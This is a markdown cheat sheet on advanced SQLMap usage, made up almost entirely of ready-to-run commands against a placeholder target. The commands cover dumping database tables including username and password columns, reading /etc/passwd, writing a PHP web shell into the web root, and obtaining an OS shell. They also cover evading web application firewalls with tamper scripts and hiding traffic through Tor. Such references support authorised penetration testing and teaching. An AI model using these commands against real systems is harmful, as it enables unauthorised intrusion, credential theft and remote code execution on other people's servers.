# 🕷️ SQLMap Advanced Usage

## Overview

SQLMap is the defacto standard for automated SQL injection detection and exploitation. This page covers beyond-basics flags and real-world usage patterns.

---

## Basic Syntax

```bash
# GET parameter
sqlmap -u "https://target.com/page?id=1"

# POST request
sqlmap -u "https://target.com/login" --data "user=admin&pass=test"

# From Burp saved request file
sqlmap -r request.txt

# With cookie
sqlmap -u "https://target.com/" --cookie "id=1"

# With header injection
sqlmap -u "https://target.com/" -H "X-Forwarded-For: 1*"

# JSON body
sqlmap -u "https://target.com/api" --data '{"id": 1}' \
  -H "Content-Type: application/json"
```

---

## Specifying Injection Point

```bash
# Mark injection point with *
sqlmap -u "https://target.com/page?id=1*"
sqlmap -u "https://target.com/" --cookie "session=abc*"
sqlmap -r request.txt -p "id,name"   # specify which params to test
```

---

## Database Enumeration

```bash
# List databases
sqlmap -u "https://target.com/?id=1" --dbs

# List tables in database
sqlmap -u "https://target.com/?id=1" -D db_name --tables

# List columns in table
sqlmap -u "https://target.com/?id=1" -D db_name -T users --columns

# Dump table data
sqlmap -u "https://target.com/?id=1" -D db_name -T users --dump

# Dump specific columns
sqlmap -u "https://target.com/?id=1" -D db_name -T users -C "username,password" --dump

# Dump all databases
sqlmap -u "https://target.com/?id=1" --dump-all
```

---

## Technique Selection

```bash
# Force specific technique
--technique=B    # Boolean-based blind
--technique=E    # Error-based
--technique=U    # Union-based
--technique=S    # Stacked queries
--technique=T    # Time-based blind
--technique=Q    # Inline queries

# Example:
sqlmap -u "https://target.com/?id=1" --technique=TE
```

---

## Level & Risk

```bash
# Level: 1-5 (higher = more tests, more payloads)
# Risk: 1-3 (higher = more dangerous tests, may modify DB)
sqlmap -u "https://target.com/?id=1" --level=5 --risk=3

# Default is level=1, risk=1
```

---

## DBMS-Specific Operations

```bash
# Current user
sqlmap -u "https://target.com/?id=1" --current-user

# Current database
sqlmap -u "https://target.com/?id=1" --current-db

# Check if DBA
sqlmap -u "https://target.com/?id=1" --is-dba

# Execute SQL query
sqlmap -u "https://target.com/?id=1" --sql-query "SELECT @@version"

# Read file (MySQL, requires FILE privilege)
sqlmap -u "https://target.com/?id=1" --file-read "/etc/passwd"

# Write file (MySQL, requires FILE privilege)
sqlmap -u "https://target.com/?id=1" --file-write "shell.php" \
  --file-dest "/var/www/html/shell.php"

# OS shell (if stacked queries available)
sqlmap -u "https://target.com/?id=1" --os-shell

# OS command execution
sqlmap -u "https://target.com/?id=1" --os-cmd "id"
```

---

## WAF Bypass

```bash
# Use tamper scripts
sqlmap -u "https://target.com/?id=1" --tamper=space2comment
sqlmap -u "https://target.com/?id=1" --tamper=charencode
sqlmap -u "https://target.com/?id=1" --tamper=randomcase
sqlmap -u "https://target.com/?id=1" --tamper=between

# Chain multiple tampers
sqlmap -u "https://target.com/?id=1" \
  --tamper=space2comment,charencode,randomcase

# Common tamper scripts:
# space2comment → replaces spaces with /**/
# charencode → url-encodes chars
# randomcase → randomizes case
# between → replaces > with BETWEEN X AND Y
# unmagicquotes → strips magic quotes
# base64encode → base64 encodes the payload
```

---

## Proxy & Stealth

```bash
# Route through Burp
sqlmap -u "https://target.com/?id=1" --proxy "http://127.0.0.1:8080"

# Route through Tor
sqlmap -u "https://target.com/?id=1" --tor --tor-type SOCKS5

# Delay between requests (seconds)
sqlmap -u "https://target.com/?id=1" --delay=1

# Randomize User-Agent
sqlmap -u "https://target.com/?id=1" --random-agent

# Use specific User-Agent
sqlmap -u "https://target.com/?id=1" --user-agent "Mozilla/5.0"
```

---

## Output & Verbosity

```bash
# Verbosity levels: 0-6
-v 0    # Silent
-v 1    # Default
-v 6    # Everything (debug)

# Output directory
sqlmap -u "https://target.com/?id=1" --output-dir "/tmp/sqlmap_output"
```

---

## Checklist

- [ ] Test each parameter individually (`-p param`)
- [ ] Try all HTTP methods for the endpoint
- [ ] Use `--level 5 --risk 2` for thorough testing
- [ ] Use tamper scripts if WAF is blocking
- [ ] Check `--is-dba` after confirming injection
- [ ] Try `--os-shell` for RCE if stacked queries available
- [ ] Use `--file-read /etc/passwd` for file read testing

---

## References

- [SQLMap GitHub](https://github.com/sqlmapproject/sqlmap)
- [SQLMap Wiki](https://github.com/sqlmapproject/sqlmap/wiki)
- [SQLMap Tamper Scripts](https://github.com/sqlmapproject/sqlmap/tree/master/tamper)
